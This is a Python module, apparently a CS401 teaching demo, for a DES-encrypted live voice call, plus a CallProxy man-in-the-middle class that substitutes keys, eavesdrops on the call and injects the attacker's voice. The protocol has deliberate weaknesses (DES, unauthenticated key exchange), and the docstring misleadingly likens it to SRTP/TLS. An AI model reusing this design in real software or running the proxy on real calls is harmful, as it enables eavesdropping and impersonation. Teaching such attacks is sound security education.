"""
Live encrypted voice call (full-duplex) for CS401.

Unlike the message path (one text/voice note at a time), this streams live
microphone audio between two laptops in real time, encrypted with DES, so you
can hold an actual call. A third laptop (the Attacker) can relay the call in the
middle: LISTEN to it live, or TAKE OVER - cut the real caller off and speak in
their place.

How the crypto works for a call:
  * At the start of the call the two sides exchange RSA public keys and agree on
    ONE DES session key (the caller picks it and sends it RSA-encrypted). This is
    the standard way real calls work: one key exchange, then fast symmetric
    encryption on every packet.
  * Each ~0.1 s audio chunk is encrypted with DES-CBC (fresh IV per chunk) and
    sent. There is no per-chunk signature (signing every 0.1 s would add delay);
    confidentiality is kept by DES, exactly as in SRTP/TLS media.

Audio is abstracted behind a tiny AudioIO so the networking and crypto can be
tested without a microphone (the GUI uses the real sounddevice backend).
"""

import socket
import struct
import threading
import time

from crypto import des_cipher, rsa_keyexchange

SAMPLE_RATE = 16000
CHANNELS = 1
CHUNK = 1600                      # samples per packet -> 0.1 s at 16 kHz
CALL_PORT = 12348                 # live call uses its own port (not the message port)


# ---------------------------------------------------------------------------
# Framing
# ---------------------------------------------------------------------------
def _send_frame(sock, data: bytes):
    sock.sendall(struct.pack(">I", len(data)) + data)


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError
        buf += chunk
    return buf


def _recv_frame(sock) -> bytes:
    (n,) = struct.unpack(">I", _recv_exactly(sock, 4))
    return _recv_exactly(sock, n)


# ---------------------------------------------------------------------------
# Audio backends (real vs mock) - so tests run without a microphone
# ---------------------------------------------------------------------------
class RealAudio:
    """Microphone + speaker via sounddevice (used by the GUI on the laptops)."""

    def open(self):
        import sounddevice as sd
        self._sd = sd
        self.inp = sd.InputStream(samplerate=SAMPLE_RATE, channels=CHANNELS,
                                  dtype="int16", blocksize=CHUNK)
        self.out = sd.OutputStream(samplerate=SAMPLE_RATE, channels=CHANNELS,
                                   dtype="int16", blocksize=CHUNK)
        self.inp.start(); self.out.start()

    def read(self) -> bytes:
        data, _ = self.inp.read(CHUNK)
        return bytes(data)

    def play(self, pcm: bytes):
        import numpy as np
        self.out.write(np.frombuffer(pcm, dtype="int16").reshape(-1, CHANNELS))

    def close(self):
        for s in (getattr(self, "inp", None), getattr(self, "out", None)):
            try:
                s.stop(); s.close()
            except Exception:
                pass


class MockAudio:
    """Headless backend for tests: reads from a list of chunks, records plays."""

    def __init__(self, chunks=None):
        self._chunks = list(chunks or [])
        self._i = 0
        self.played = []

    def open(self):
        pass

    def read(self) -> bytes:
        if self._i < len(self._chunks):
            c = self._chunks[self._i]; self._i += 1
            return c
        return b"\x00\x00" * CHUNK      # silence once the script is exhausted

    def play(self, pcm: bytes):
        self.played.append(pcm)

    def close(self):
        pass


# ---------------------------------------------------------------------------
# Call endpoint (one laptop in the call) - full duplex
# ---------------------------------------------------------------------------
class CallEndpoint:
    def __init__(self, audio=None, on_log=None):
        self.audio = audio if audio is not None else RealAudio()
        self.on_log = on_log or (lambda m: None)
        self.my_priv, self.my_pub = rsa_keyexchange.generate_rsa_keypair(2048)
        self.peer_pub = None
        self.key = None               # shared DES session key
        self.sock = None
        self._srv = None
        self.running = False
        self.muted = False            # when True we send silence (mic off)
        self._threads = []

    def my_fingerprint(self):
        return rsa_keyexchange.key_fingerprint(self.my_pub)

    def peer_fingerprint(self):
        return rsa_keyexchange.key_fingerprint(self.peer_pub)

    # ---- set up the call ----
    def call(self, host, port=CALL_PORT, timeout=5, retries=12):
        """Caller side: connect and pick the session key. Retries for a few
        seconds so it is OK if the other side presses Live Call a moment later."""
        last = None
        for _ in range(retries):
            try:
                self.sock = socket.create_connection((host, port), timeout=timeout)
                break
            except OSError as e:
                last = e
                self.on_log("waiting for the other side to answer ...")
                time.sleep(0.6)
        else:
            raise ConnectionError(f"could not reach {host}:{port} ({last})")
        self.sock.settimeout(None)
        peer_pem = _recv_frame(self.sock)                      # callee's key
        self.peer_pub = rsa_keyexchange.import_public_key(peer_pem)
        _send_frame(self.sock, rsa_keyexchange.export_public_key(self.my_pub))
        self.key = des_cipher.generate_des_key()               # caller picks key
        _send_frame(self.sock, rsa_keyexchange.encrypt_des_key(self.key, self.peer_pub))
        self._start()
        return self.peer_fingerprint()

    def answer(self, port=CALL_PORT):
        """Callee side: wait for one call, then run it."""
        self._srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._srv.bind(("0.0.0.0", port)); self._srv.listen(1)
        conn, addr = self._srv.accept()
        self.sock = conn
        _send_frame(self.sock, rsa_keyexchange.export_public_key(self.my_pub))
        peer_pem = _recv_frame(self.sock)                      # caller's key
        self.peer_pub = rsa_keyexchange.import_public_key(peer_pem)
        enc_key = _recv_frame(self.sock)
        self.key = rsa_keyexchange.decrypt_des_key(enc_key, self.my_priv)
        self._start()
        return addr[0], self.peer_fingerprint()

    # ---- the two live loops ----
    def _start(self):
        self.running = True
        self.audio.open()
        self.on_log("Call connected - DES session key agreed. Talk now.")
        self._threads = [
            threading.Thread(target=self._send_loop, daemon=True),
            threading.Thread(target=self._recv_loop, daemon=True),
        ]
        for t in self._threads:
            t.start()

    def _send_loop(self):
        silence = b"\x00\x00" * CHUNK
        try:
            while self.running:
                pcm = silence if self.muted else self.audio.read()
                _send_frame(self.sock, des_cipher.encrypt_cbc(pcm, self.key))
        except (ConnectionError, OSError, ValueError):
            pass

    def _recv_loop(self):
        try:
            while self.running:
                blob = _recv_frame(self.sock)
                self.audio.play(des_cipher.decrypt_cbc(blob, self.key))
        except (ConnectionError, OSError, ValueError):
            pass

    def set_muted(self, muted: bool):
        self.muted = muted

    def hang_up(self):
        self.running = False
        for s in (self.sock, self._srv):
            try:
                s.close()
            except Exception:
                pass
        self.audio.close()


# ---------------------------------------------------------------------------
# Call MITM proxy - relay the call, listen in, and optionally take over
# ---------------------------------------------------------------------------
class CallProxy:
    """Man-in-the-middle for a live call. Key substitution on BOTH sides, so the
    attacker holds a key with each party and can decrypt everything.

    Flags (change live):
      listening   -> play the live call through the attacker's speakers
      active      -> cut the real caller off and send the attacker's own mic to
                     the callee ("stop, then I speak")
    """

    def __init__(self, callee_host, callee_port=CALL_PORT, listen_port=CALL_PORT,
                 audio=None, on_log=None):
        self.callee_host = callee_host
        self.callee_port = callee_port
        self.listen_port = listen_port
        self.audio = audio if audio is not None else RealAudio()
        self.on_log = on_log or (lambda m: None)
        self.listening = False
        self.active = False
        self.running = False
        self._srv = None
        self._audio_open = False
        self._priv_c, self._pub_c = rsa_keyexchange.generate_rsa_keypair(2048)  # to caller
        self._priv_s, self._pub_s = rsa_keyexchange.generate_rsa_keypair(2048)  # to callee
        self.key_caller = None        # shared with the caller
        self.key_callee = None        # shared with the callee
        self._up = None               # socket to the callee

    def start(self):
        self._srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._srv.bind(("0.0.0.0", self.listen_port)); self._srv.listen(1)
        self.running = True
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        try:
            caller, _ = self._srv.accept()
        except OSError:
            return
        try:
            up = socket.create_connection((self.callee_host, self.callee_port))
        except OSError as e:
            self.on_log(f"cannot reach callee: {e}"); caller.close(); return
        self._up = up

        # Handshake with the callee (we act as the caller).
        callee_pem = _recv_frame(up)
        real_callee_pub = rsa_keyexchange.import_public_key(callee_pem)
        _send_frame(up, rsa_keyexchange.export_public_key(self._pub_s))
        self.key_callee = des_cipher.generate_des_key()
        _send_frame(up, rsa_keyexchange.encrypt_des_key(self.key_callee, real_callee_pub))

        # Handshake with the caller (we act as the callee).
        _send_frame(caller, rsa_keyexchange.export_public_key(self._pub_c))
        caller_pem = _recv_frame(caller)
        self.key_caller = rsa_keyexchange.import_public_key(caller_pem)  # (kept for fp)
        enc_key = _recv_frame(caller)
        self.key_caller = rsa_keyexchange.decrypt_des_key(enc_key, self._priv_c)

        self.on_log("KEYSUB done: the attacker now holds a key with each side. "
                    "Fingerprints on the two phones will NOT match.")
        if self.audio and not self._audio_open:
            try:
                self.audio.open(); self._audio_open = True
            except Exception:
                pass
        threading.Thread(target=self._caller_to_callee, args=(caller, up), daemon=True).start()
        threading.Thread(target=self._callee_to_caller, args=(up, caller), daemon=True).start()
        threading.Thread(target=self._inject_loop, args=(up,), daemon=True).start()

    def _caller_to_callee(self, caller, up):
        """Real caller's voice -> (listen) -> callee, unless we are taking over."""
        try:
            while self.running:
                blob = _recv_frame(caller)
                pcm = des_cipher.decrypt_cbc(blob, self.key_caller)
                if self.listening and not self.active:
                    self._safe_play(pcm)
                if self.active:
                    continue          # drop the caller - we are speaking instead
                _send_frame(up, des_cipher.encrypt_cbc(pcm, self.key_callee))
        except (ConnectionError, OSError, ValueError):
            pass

    def _callee_to_caller(self, up, caller):
        """Callee's voice -> (listen) -> caller."""
        try:
            while self.running:
                blob = _recv_frame(up)
                pcm = des_cipher.decrypt_cbc(blob, self.key_callee)
                if self.listening:
                    self._safe_play(pcm)
                _send_frame(caller, des_cipher.encrypt_cbc(pcm, self.key_caller))
        except (ConnectionError, OSError, ValueError):
            pass

    def _inject_loop(self, up):
        """While 'active', send the attacker's own microphone to the callee."""
        try:
            while self.running:
                if self.active:
                    pcm = self.audio.read() if self._audio_open else b"\x00\x00" * CHUNK
                    _send_frame(up, des_cipher.encrypt_cbc(pcm, self.key_callee))
                else:
                    import time; time.sleep(0.05)
        except (ConnectionError, OSError, ValueError):
            pass

    def _safe_play(self, pcm):
        try:
            if self._audio_open:
                self.audio.play(pcm)
        except Exception:
            pass

    def stop(self):
        self.running = False
        for s in (self._srv, self._up):
            try:
                s.close()
            except Exception:
                pass
        try:
            self.audio.close()
        except Exception:
            pass
